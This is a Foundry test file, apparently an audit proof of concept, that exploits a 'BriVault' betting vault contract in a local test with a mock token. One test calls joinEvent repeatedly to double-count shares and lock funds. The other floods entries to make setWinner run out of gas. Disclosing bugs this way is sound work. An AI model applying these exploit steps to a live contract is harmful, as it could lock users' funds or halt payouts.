// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import {Test, console} from "forge-std/Test.sol";
import {BriVault} from "../src/briVault.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {MockERC20} from "./MockErc20.t.sol";

contract Poc2 is Test {
    BriVault v; MockERC20 t;
    address owner = makeAddr("owner");
    address u1 = makeAddr("u1"); address u2 = makeAddr("u2");
    uint256 start; uint256 end_;
    string[48] c;
    function setUp() public {
        start = block.timestamp + 2 days; end_ = start + 31 days;
        t = new MockERC20("M","M");
        t.mint(u1, 100 ether); t.mint(u2, 100 ether);
        vm.prank(owner);
        v = new BriVault(IERC20(address(t)), 150, start, makeAddr("fee"), 0.0002 ether, end_);
        for (uint i; i<48; i++) c[i] = string(abi.encodePacked("T", vm.toString(i)));
        vm.prank(owner); v.setCountry(c);
        vm.prank(u1); t.approve(address(v), type(uint256).max);
        vm.prank(u2); t.approve(address(v), type(uint256).max);
    }
    function test_R4_double_count_locks_funds() public {
        vm.prank(u1); v.deposit(5 ether, u1);
        vm.prank(u2); v.deposit(5 ether, u2);
        vm.startPrank(u1); v.joinEvent(0); v.joinEvent(0); v.joinEvent(0); vm.stopPrank();
        vm.prank(u2); v.joinEvent(0);
        vm.warp(end_+1);
        vm.prank(owner); v.setWinner(0);
        console.log("totalWinnerShares:", v.totalWinnerShares());
        uint a=t.balanceOf(u1); uint b=t.balanceOf(u2);
        vm.prank(u1); v.withdraw(); vm.prank(u2); v.withdraw();
        console.log("u1 got:", t.balanceOf(u1)-a);
        console.log("u2 got:", t.balanceOf(u2)-b);
        console.log("left in vault:", t.balanceOf(address(v)));
        console.log("shares supply left:", v.totalSupply());
    }
    function test_R4_dos_gas() public {
        vm.prank(u1); v.deposit(5 ether, u1);
        vm.startPrank(u1);
        uint256 g0 = gasleft();
        for (uint i; i<3000; i++) v.joinEvent(0);
        console.log("avg gas per joinEvent:", (g0-gasleft())/3000);
        vm.stopPrank();
        vm.warp(end_+1);
        vm.prank(owner);
        uint256 g1 = gasleft();
        v.setWinner(0);
        console.log("setWinner gas at 3000 entries:", g1-gasleft());
    }
}
